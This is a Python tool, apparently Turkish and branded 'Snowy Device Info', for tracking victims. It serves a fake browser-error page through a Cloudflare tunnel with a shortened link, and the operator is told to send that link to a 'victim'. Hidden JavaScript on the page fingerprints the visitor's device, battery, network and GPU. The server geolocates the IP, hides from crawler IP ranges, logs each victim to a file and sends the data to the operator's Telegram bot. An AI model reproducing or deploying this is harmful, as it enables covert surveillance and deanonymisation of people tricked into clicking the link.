#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import os
import sys
import time
import re
import json
import subprocess
import threading
import requests
import socket
import logging
from datetime import datetime
from flask import Flask, request, render_template_string

logging.getLogger('werkzeug').setLevel(logging.ERROR)
logging.getLogger('urllib3').setLevel(logging.ERROR)

app = Flask(__name__)

ACCENT = '\033[96m'
BOLD = '\033[1m'
WHITE = '\033[97m'
YELLOW = '\033[93m'
GREEN = '\033[92m'
RED = '\033[91m'
BLUE = '\033[94m'
CYAN = '\033[96m'
RESET = '\033[0m'

BOT_TOKEN = ""
CHAT_ID = ""
TUNNEL_URL = ""
TUNNEL_PROCESS = None
PORT = 5000
VISITOR_COUNT = 0
PROCESSED_VISITORS = set()
BOT_COUNT = 0
LOCK = threading.Lock()

def clear():
    # V2.100.0: Windows'ta "clear" yok → cls
    os.system('cls' if os.name == 'nt' else 'clear')

def banner():
    clear()
    print(f"""
{ACCENT}{BOLD}
    ███████╗███╗   ██╗ ██████╗ ██╗    ██╗██╗   ██╗
    ██╔════╝████╗  ██║██╔═══██╗██║    ██║╚██╗ ██╔╝
    ███████╗██╔██╗ ██║██║   ██║██║ █╗ ██║ ╚████╔╝ 
    ╚════██║██║╚██╗██║██║   ██║██║███╗██║  ╚██╔╝  
    ███████║██║ ╚████║╚██████╔╝╚███╔███╔╝   ██║   
    ╚══════╝╚═╝  ╚═══╝ ╚═════╝  ╚══╝╚══╝    ╚═╝   
                                                    
{WHITE}           🔍 SNOWY DEVICE INFO
{YELLOW}           📱 Telegram: @SnowyHQ
{YELLOW}           📢 Kanal: @SnowyTools
{RESET}""")

def send_telegram(message):
    global BOT_TOKEN, CHAT_ID
    if BOT_TOKEN and CHAT_ID:
        try:
            url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
            data = {'chat_id': CHAT_ID, 'text': message, 'parse_mode': 'HTML'}
            requests.post(url, data=data, timeout=5)
        except:
            pass

def check_cloudflared():
    # V2.100.0-FIX: eskiden her durumda True dönüyordu (FileNotFoundError yakalanmıyordu)
    try:
        r = subprocess.run(['cloudflared', '--version'], capture_output=True, timeout=5)
        return r.returncode == 0
    except Exception:
        return False

def install_cloudflared():
    print(f"{YELLOW}[*] Cloudflared kuruluyor...{RESET}")
    try:
        # V2.100.0: Windows'ta pkg/apt yok — winget dene
        if os.name == "nt":
            os.system('winget install --id Cloudflare.cloudflared --silent --accept-package-agreements --accept-source-agreements')
        else:
            os.system('pkg install cloudflared -y 2>/dev/null || apt install cloudflared -y 2>/dev/null')
        time.sleep(2)
        return check_cloudflared()
    except Exception:
        return False

def start_tunnel():
    global TUNNEL_URL, TUNNEL_PROCESS, PORT
    
    print(f"{YELLOW}[+] Cloudflare Tunnel başlatılıyor...{RESET}")
    
    if not check_cloudflared():
        if not install_cloudflared():
            print(f"{RED}❌ Cloudflared kurulamadı!{RESET}")
            return None
    
    try:
        TUNNEL_PROCESS = subprocess.Popen(
            ['cloudflared', 'tunnel', '--url', f'http://localhost:{PORT}'],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.PIPE,
            text=True,
            bufsize=1
        )
        
        print(f"{YELLOW}[+] Tunnel bağlantısı bekleniyor...{RESET}")
        
        timeout = 30
        start_time = time.time()
        
        while time.time() - start_time < timeout:
            line = TUNNEL_PROCESS.stderr.readline()
            if not line:
                time.sleep(0.5)
                continue
                
            if 'https://' in line and '.trycloudflare.com' in line:
                match = re.search(r'https://[a-zA-Z0-9-]+\.trycloudflare\.com', line)
                if match:
                    TUNNEL_URL = match.group(0)
                    print(f"\n{GREEN}✅ TUNNEL BAŞARIYLA BAŞLATILDI!{RESET}")
                    return TUNNEL_URL
        
        if not TUNNEL_URL:
            print(f"{RED}❌ Tunnel URL alınamadı!{RESET}")
            return None
                    
    except Exception as e:
        print(f"{RED}❌ Tunnel hatası: {e}{RESET}")
    
    return None

def shorten_url(long_url):
    try:
        api_url = "https://urlsmush.com/api.php"
        response = requests.post(api_url, json={"url": long_url}, headers={"Content-Type": "application/json"}, timeout=10)
        if response.status_code == 200:
            data = response.json()
            if data.get('status') == 'success':
                short_url = data.get('data', {}).get('short_url')
                if short_url:
                    return short_url
    except:
        pass
    return long_url

BOT_IP_PREFIXES = [
    '66.', '66.249.', '66.102.', '74.125.', '142.250.', '216.239.',
    '35.0.', '34.0.', '8.8.', '108.177.', '172.217.', '173.194.',
    '192.178.', '157.240.', '69.171.', '31.13.', '179.60.', '131.253.',
    '207.46.', '52.167.', '40.77.', '157.55.', '40.0.', '52.0.', '54.0.',
    '13.0.', '18.0.', '20.0.', '104.16.', '104.17.', '104.18.', '104.19.',
    '104.20.', '104.21.', '104.22.', '104.23.', '104.24.', '104.25.',
    '104.26.', '172.64.', '172.65.', '172.66.', '172.67.',
]

SPECIAL_BOT_IPS = [
    '74.125.212.32', '66.102.9.38', '66.102.8.129', '66.102.9.32',
    '66.249.83.107', '74.125.208.75', '66.102.8.131', '66.249.83.',
    '66.249.80.', '66.249.81.', '66.249.82.', '66.249.84.', '66.249.85.',
    '66.249.86.', '66.249.87.', '66.249.88.', '66.249.89.', '66.249.90.',
    '66.249.91.', '66.249.92.', '66.249.93.', '66.249.94.', '66.249.95.',
    '66.249.96.', '66.249.97.', '66.249.98.', '66.249.99.',
]

def is_bot(ip):
    for bot_ip in SPECIAL_BOT_IPS:
        if ip == bot_ip or ip.startswith(bot_ip):
            return True, "ÖZEL ENGELLİ"
    
    ip_parts = ip.split('.')
    if len(ip_parts) >= 1 and ip_parts[0] == '66':
        return True, "66 İLE BAŞLAYAN IP (KESİN ENGEL)"
    
    for prefix in BOT_IP_PREFIXES:
        if ip.startswith(prefix):
            return True, "BOT"
    
    return False, None

def get_real_ip():
    if request.headers.get('CF-Connecting-IP'):
        return request.headers.get('CF-Connecting-IP')
    if request.headers.get('X-Forwarded-For'):
        return request.headers.get('X-Forwarded-For').split(',')[0]
    if request.headers.get('X-Real-IP'):
        return request.headers.get('X-Real-IP')
    return request.remote_addr

def get_location(ip):
    if ip.startswith('127.') or ip.startswith('192.168.') or ip.startswith('10.') or ip == 'localhost':
        return {'ulke': 'Yerel Ağ', 'sehir': 'Localhost', 'lat': '-', 'lon': '-', 'isp': 'Yerel', 'tz': 'Yerel', 'ulke_kod': 'LOCAL', 'postal': '-'}
    
    try:
        r = requests.get(f'https://ipapi.co/{ip}/json/', timeout=5)
        if r.status_code == 200:
            d = r.json()
            if d.get('country_name'):
                return {
                    'ulke': d.get('country_name', 'Bilinmiyor'),
                    'ulke_kod': d.get('country_code', '?'),
                    'sehir': d.get('city', 'Bilinmiyor'),
                    'lat': d.get('latitude', '-'),
                    'lon': d.get('longitude', '-'),
                    'isp': d.get('org', 'Bilinmiyor'),
                    'tz': d.get('timezone', 'Bilinmiyor'),
                    'postal': d.get('postal', '?')
                }
    except:
        pass
    
    try:
        r = requests.get(f'http://ip-api.com/json/{ip}', timeout=5)
        if r.status_code == 200:
            d = r.json()
            if d.get('status') == 'success':
                return {
                    'ulke': d.get('country', 'Bilinmiyor'),
                    'ulke_kod': d.get('countryCode', '?'),
                    'sehir': d.get('city', 'Bilinmiyor'),
                    'lat': d.get('lat', '-'),
                    'lon': d.get('lon', '-'),
                    'isp': d.get('isp', 'Bilinmiyor'),
                    'tz': d.get('timezone', 'Bilinmiyor'),
                    'postal': d.get('zip', '?')
                }
    except:
        pass
    
    return {
        'ulke': 'Bilinmiyor',
        'ulke_kod': '?',
        'sehir': 'Bilinmiyor',
        'lat': '-',
        'lon': '-',
        'isp': 'Bilinmiyor',
        'tz': 'Bilinmiyor',
        'postal': '?'
    }

DEVICE_PAGE = '''<!DOCTYPE html>
<html lang="tr">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <meta name="robots" content="noindex, nofollow">
    <title>Bağlantı Hatası</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            background: #f2f2f2;
            font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, Arial, sans-serif;
            min-height: 100vh;
            display: flex;
            align-items: center;
            justify-content: center;
            padding: 20px;
        }
        .error-box {
            background: white;
            border-radius: 20px;
            box-shadow: 0 20px 40px rgba(0,0,0,0.1);
            max-width: 500px;
            width: 100%;
            padding: 45px 35px;
            text-align: center;
        }
        .icon { font-size: 75px; margin-bottom: 20px; }
        h2 { color: #333; margin-bottom: 12px; font-size: 24px; font-weight: 600; }
        .error-code { 
            background: #f8f9fa; 
            padding: 10px 20px; 
            border-radius: 40px; 
            display: inline-block;
            font-family: monospace;
            color: #dc3545;
            margin: 20px 0;
            font-size: 14px;
            border: 1px solid #e0e0e0;
        }
        .url {
            background: #f8f9fa;
            padding: 14px;
            border-radius: 12px;
            font-family: monospace;
            font-size: 13px;
            color: #666;
            word-break: break-all;
            margin: 20px 0;
            border: 1px solid #e0e0e0;
        }
        button {
            background: #0066cc;
            color: white;
            border: none;
            padding: 12px 28px;
            border-radius: 40px;
            font-size: 14px;
            font-weight: 500;
            cursor: pointer;
            margin-top: 15px;
        }
        button:hover { background: #0052a3; }
        .details { margin-top: 25px; font-size: 11px; color: #999; }
        hr { margin: 25px 0 15px; border: none; border-top: 1px solid #eee; }
    </style>
</head>
<body>
    <div class="error-box">
        <div class="icon">🌐</div>
        <h2>Bu siteye ulaşılamıyor</h2>
        <div class="error-code">ERR_CONNECTION_TIMED_OUT</div>
        <div class="url">{{ url }}</div>
        <p style="font-size: 14px; color: #666;">Site çok uzun süre yanıt vermedi.</p>
        <button onclick="location.reload()">Tekrar Dene</button>
        <hr>
        <div class="details">
            DNS_PROBE_FINISHED_NXDOMAIN<br>
            {{ time }}
        </div>
    </div>
    <script>
        (function() {
            let visitorId = sessionStorage.getItem('visitor_id');
            if (!visitorId) {
                visitorId = 'v_' + Date.now() + '_' + Math.random().toString(36).substr(2, 9);
                sessionStorage.setItem('visitor_id', visitorId);
            }
            
            var info = {
                visitorId: visitorId,
                timestamp: new Date().toLocaleString('tr-TR'),
                userAgent: navigator.userAgent,
                platform: navigator.platform,
                language: navigator.language,
                languages: navigator.languages.join(', '),
                cookieEnabled: navigator.cookieEnabled,
                doNotTrack: navigator.doNotTrack || 'Desteklenmiyor',
                hardwareConcurrency: navigator.hardwareConcurrency || 'Bilinmiyor',
                deviceMemory: navigator.deviceMemory || 'Bilinmiyor',
                maxTouchPoints: navigator.maxTouchPoints || 0,
                screenWidth: screen.width,
                screenHeight: screen.height,
                screenColorDepth: screen.colorDepth,
                screenOrientation: screen.orientation ? screen.orientation.type : (window.orientation === 0 ? 'portrait-primary' : 'landscape-primary'),
                batteryLevel: 'Bilinmiyor',
                batteryCharging: 'Bilinmiyor',
                networkType: 'Bilinmiyor',
                networkSpeed: 'Bilinmiyor',
                networkRtt: 'Bilinmiyor',
                geolocation: 'geolocation' in navigator ? 'Var' : 'Yok',
                bluetooth: 'bluetooth' in navigator ? 'Var' : 'Yok',
                clipboard: 'clipboard' in navigator ? 'Var' : 'Yok',
                credentials: 'credentials' in navigator ? 'Var' : 'Yok',
                permissions: 'permissions' in navigator ? 'Var' : 'Yok',
                online: navigator.onLine ? 'Evet' : 'Hayır',
                javaEnabled: navigator.javaEnabled ? navigator.javaEnabled() : false,
                webglVendor: 'Bilinmiyor',
                webglRenderer: 'Bilinmiyor',
                timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
                timezoneOffset: new Date().getTimezoneOffset()
            };
            
            if ('getBattery' in navigator) {
                navigator.getBattery().then(function(battery) {
                    info.batteryLevel = Math.round(battery.level * 100) + '%';
                    info.batteryCharging = battery.charging ? 'Evet (Şarj Oluyor)' : 'Hayır (Pil ile)';
                    sendData(info);
                }).catch(function() { sendData(info); });
            } else { sendData(info); }
            
            var conn = navigator.connection || navigator.mozConnection || navigator.webkitConnection;
            if (conn) {
                info.networkType = conn.type || conn.effectiveType || 'Bilinmiyor';
                info.networkSpeed = conn.downlink ? conn.downlink + ' Mbps' : 'Bilinmiyor';
                info.networkRtt = conn.rtt ? conn.rtt + ' ms' : 'Bilinmiyor';
            }
            
            var canvas = document.createElement('canvas');
            var gl = canvas.getContext('webgl') || canvas.getContext('experimental-webgl');
            if (gl) {
                var debugInfo = gl.getExtension('WEBGL_debug_renderer_info');
                if (debugInfo) {
                    info.webglVendor = gl.getParameter(debugInfo.UNMASKED_VENDOR_WEBGL);
                    info.webglRenderer = gl.getParameter(debugInfo.UNMASKED_RENDERER_WEBGL);
                }
            }
            
            function sendData(data) {
                fetch('/collect', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify(data)
                }).catch(function(e) {});
            }
        })();
    </script>
</body>
</html>'''

@app.route('/')
def index():
    return render_template_string(DEVICE_PAGE, url=request.url, time=datetime.now().strftime('%d.%m.%Y %H:%M:%S'))

@app.route('/collect', methods=['POST'])
def collect():
    global VISITOR_COUNT, BOT_COUNT
    
    try:
        js_data = request.json
        ip = get_real_ip()
        visitor_id = js_data.get('visitorId', 'unknown')
        
        is_bot_ip, bot_type = is_bot(ip)
        
        if is_bot_ip:
            with LOCK:
                BOT_COUNT += 1
                bot_count = BOT_COUNT
            print(f"🤖 {bot_type} ENGELLENDİ #{bot_count} | IP: {ip}")
            return {'status': 'ok', 'bot': True}
        
        unique_key = f"{ip}_{visitor_id}"
        
        with LOCK:
            if unique_key in PROCESSED_VISITORS:
                print(f"⚠️ Tekrar eden: {ip}")
                return {'status': 'ok', 'duplicate': True}
            
            PROCESSED_VISITORS.add(unique_key)
            VISITOR_COUNT += 1
            visitor_count = VISITOR_COUNT
            target_chat_id = CHAT_ID
            
            if len(PROCESSED_VISITORS) > 10000:
                PROCESSED_VISITORS.clear()
        
        loc = get_location(ip)
        
        print(f"""
{GREEN}{BOLD}══════════════════════════════════════════════════════{RESET}
{GREEN}{BOLD}📥 GERÇEK KURBAN #{visitor_count}{RESET}
{YELLOW}🌐 IP: {ip}{RESET}
{YELLOW}📍 Ülke: {loc['ulke']} ({loc['ulke_kod']}){RESET}
{YELLOW}🏙️ Şehir: {loc['sehir']}{RESET}
{YELLOW}🗺️ Koordinat: {loc['lat']}, {loc['lon']}{RESET}
{YELLOW}🔌 ISS: {loc['isp']}{RESET}
{YELLOW}🕐 Zaman Dilimi: {loc['tz']}{RESET}
{YELLOW}📱 Platform: {js_data.get('platform', '?')}{RESET}
{YELLOW}🌍 Dil: {js_data.get('language', '?')}{RESET}
{YELLOW}💪 RAM: {js_data.get('deviceMemory', '?')} GB{RESET}
{YELLOW}💪 CPU: {js_data.get('hardwareConcurrency', '?')} çekirdek{RESET}
{YELLOW}🖥️ Ekran: {js_data.get('screenWidth', '?')}x{js_data.get('screenHeight', '?')}{RESET}
{YELLOW}🔋 Pil: {js_data.get('batteryLevel', '?')} ({js_data.get('batteryCharging', '?')}){RESET}
{YELLOW}📡 Ağ: {js_data.get('networkType', '?')} - {js_data.get('networkSpeed', '?')}{RESET}
{YELLOW}🎮 GPU: {js_data.get('webglVendor', '?')} - {js_data.get('webglRenderer', '?')}{RESET}
{YELLOW}⏰ Zaman: {js_data.get('timestamp', '?')}{RESET}
{GREEN}{BOLD}══════════════════════════════════════════════════════{RESET}
""")
        
        cookie = 'Açık' if js_data.get('cookieEnabled') else 'Kapalı'
        online = 'Evet' if js_data.get('online') else 'Hayır'
        user_agent_full = js_data.get('userAgent', '?')
        
        message = f"""🔥 <b>YENİ KURBAN #{visitor_count}</b> 🔥
📅 <b>Zaman:</b> {datetime.now().strftime('%d.%m.%Y %H:%M:%S')}

🌍 <b>KONUM BİLGİLERİ</b>
📍 IP Adresi: {ip}
📍 Ülke: {loc['ulke']} ({loc['ulke_kod']})
📍 Şehir: {loc['sehir']}
📍 Koordinat: {loc['lat']}, {loc['lon']}
📍 ISS: {loc['isp']}
📍 Zaman Dilimi: {loc['tz']}

📱 <b>CİHAZ BİLGİLERİ</b>
📱 User-Agent: {user_agent_full}
📱 Platform: {js_data.get('platform', '?')}
📱 Dil: {js_data.get('language', '?')}

💪 <b>DONANIM BİLGİLERİ</b>
💪 RAM: {js_data.get('deviceMemory', '?')} GB
💪 CPU Çekirdek: {js_data.get('hardwareConcurrency', '?')}
💪 Dokunma: {js_data.get('maxTouchPoints', '?')} nokta

🖥️ <b>EKRAN BİLGİLERİ</b>
🖥️ Çözünürlük: {js_data.get('screenWidth', '?')} x {js_data.get('screenHeight', '?')}
🖥️ Renk: {js_data.get('screenColorDepth', '?')} bit
🖥️ Yön: {js_data.get('screenOrientation', '?')}

🔋 <b>PİL BİLGİLERİ</b>
🔋 Seviye: {js_data.get('batteryLevel', '?')}
🔋 Şarj Durumu: {js_data.get('batteryCharging', '?')}

📡 <b>AĞ BİLGİLERİ</b>
📡 Bağlantı: {js_data.get('networkType', '?')}
📡 İnternet Hızı: {js_data.get('networkSpeed', '?')}
📡 Gecikme: {js_data.get('networkRtt', '?')}

🌐 <b>TARAYICI ÖZELLİKLERİ</b>
🌐 GPS: {js_data.get('geolocation', '?')}
🌐 Bluetooth: {js_data.get('bluetooth', '?')}
🌐 Çevrimiçi: {online}
🌐 Çerezler: {cookie}

🎮 <b>GPU BİLGİLERİ</b>
🎮 Üretici: {js_data.get('webglVendor', '?')}
🎮 Model: {js_data.get('webglRenderer', '?')}

⏰ <b>ZAMAN BİLGİLERİ</b>
⏰ Zaman Dilimi: {js_data.get('timezone', '?')}
⏰ İstemci Saati: {js_data.get('timestamp', '?')}

✅ <b>BİLGİLER KAYDEDİLDİ</b>"""
        
        if target_chat_id:
            def send():
                send_telegram(message)
            threading.Thread(target=send, daemon=True).start()
        
        with open('snowy_kurbanlar.json', 'a', encoding='utf-8') as f:
            f.write(json.dumps({
                'visit_no': visitor_count,
                'visitor_id': visitor_id,
                'timestamp': datetime.now().isoformat(),
                'ip': ip,
                'user_agent': user_agent_full,
                'location': loc,
                'device': js_data
            }, ensure_ascii=False, indent=2))
            f.write('\n')
        
        return {'status': 'ok'}
        
    except Exception as e:
        print(f"HATA: {e}")
        return {'status': 'error'}

def run_flask():
    app.run(host='0.0.0.0', port=PORT, debug=False, use_reloader=False)

def find_free_port():
    global PORT
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.bind(('', 0))
        PORT = sock.getsockname()[1]
        sock.close()
        return PORT
    except:
        PORT = 5000
        return PORT

def main():
    global BOT_TOKEN, CHAT_ID, PORT
    
    clear()
    banner()
    
    print(f"""
{WHITE}══════════════════════════════════════════════════════{RESET}
{WHITE}   🎯 SNOWY DEVICE INFO{RESET}
{WHITE}   📱 CİHAZ BİLGİ TOPLAMA ARACI{RESET}
{WHITE}══════════════════════════════════════════════════════{RESET}
""")
    
    print(f"\n{YELLOW}📌 ÖZELLİKLER:{RESET}")
    print(f"{GREEN}   ✅ Tüm detaylı cihaz bilgileri toplanır{RESET}")
    print(f"{GREEN}   ✅ IP ve konum bilgisi{RESET}")
    print(f"{GREEN}   ✅ Donanım bilgileri (RAM, CPU, Ekran){RESET}")
    print(f"{GREEN}   ✅ Tarayıcı bilgileri{RESET}")
    print(f"{GREEN}   ✅ GPU bilgileri{RESET}")
    print(f"{GREEN}   ✅ Pil bilgileri{RESET}")
    print(f"{GREEN}   ✅ Ağ bilgileri{RESET}")
    print(f"{GREEN}   ✅ Terminalde anında gösterir{RESET}")
    print(f"{GREEN}   ✅ Telegram bildirimi (opsiyonel){RESET}")
    print(f"{GREEN}   ✅ Log dosyasına kaydeder{RESET}")
    print(f"{GREEN}   ✅ Bot IP engelleme sistemi aktif{RESET}")
    print(f"{GREEN}   ✅ Cloudflare Tunnel ile link{RESET}")
    print(f"{GREEN}   ✅ URL kısaltma{RESET}\n")
    
    print(f"{YELLOW}[?] Telegram Bot Token girin (boş bırakırsanız bildirimler kapanır){RESET}")
    BOT_TOKEN = input(f"{CYAN}>>> {RESET}").strip()
    
    if BOT_TOKEN:
        print(f"{YELLOW}[?] Telegram Chat ID girin (ZORUNLU){RESET}")
        CHAT_ID = input(f"{CYAN}>>> {RESET}").strip()
        if not CHAT_ID:
            print(f"{RED}[!] Chat ID girilmedi, bildirimler kapatıldı.{RESET}")
            BOT_TOKEN = ""
            time.sleep(1)
        else:
            print(f"{GREEN}[+] Telegram bildirimleri aktif!{RESET}")
    else:
        print(f"{YELLOW}[!] Telegram bildirimleri kapatıldı.{RESET}")
    
    PORT = find_free_port()
    
    flask_thread = threading.Thread(target=run_flask, daemon=True)
    flask_thread.start()
    
    time.sleep(2)
    
    tunnel_url = start_tunnel()
    
    if tunnel_url:
        phish_link = f"{tunnel_url}"
        short = shorten_url(phish_link)
        
        print(f"""
{GREEN}{BOLD}══════════════════════════════════════════════════════{RESET}
{GREEN}{BOLD}✅ SNOWY DEVICE INFO AKTİF!{RESET}
{CYAN}🔗 LINK: {phish_link}{RESET}
""")
        
        if short and short != phish_link:
            print(f"{CYAN}📎 KISALTILMIŞ: {short}{RESET}")
        
        print(f"""
{GREEN}{BOLD}══════════════════════════════════════════════════════{RESET}
{YELLOW}📌 Linki kurbana gönderin.{RESET}
{YELLOW}📌 Kurban linke tıkladığında TÜM cihaz bilgileri gelecek.{RESET}
{YELLOW}📌 Loglar 'snowy_kurbanlar.json' dosyasına kaydedilir.{RESET}
{YELLOW}📌 Bot IP'leri otomatik engellenir!{RESET}
{GREEN}{BOLD}══════════════════════════════════════════════════════{RESET}
""")
        
        try:
            while True:
                time.sleep(1)
        except KeyboardInterrupt:
            print(f"\n{YELLOW}[!] Durduruldu!{RESET}")
            if TUNNEL_PROCESS:
                TUNNEL_PROCESS.terminate()
    else:
        print(f"{RED}❌ Tunnel bağlantısı başarısız!{RESET}")
        try:
            while True:
                time.sleep(1)
        except KeyboardInterrupt:
            print(f"\n{YELLOW}[!] Durduruldu!{RESET}")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{YELLOW}[!] Durduruldu!{RESET}")
        sys.exit(0)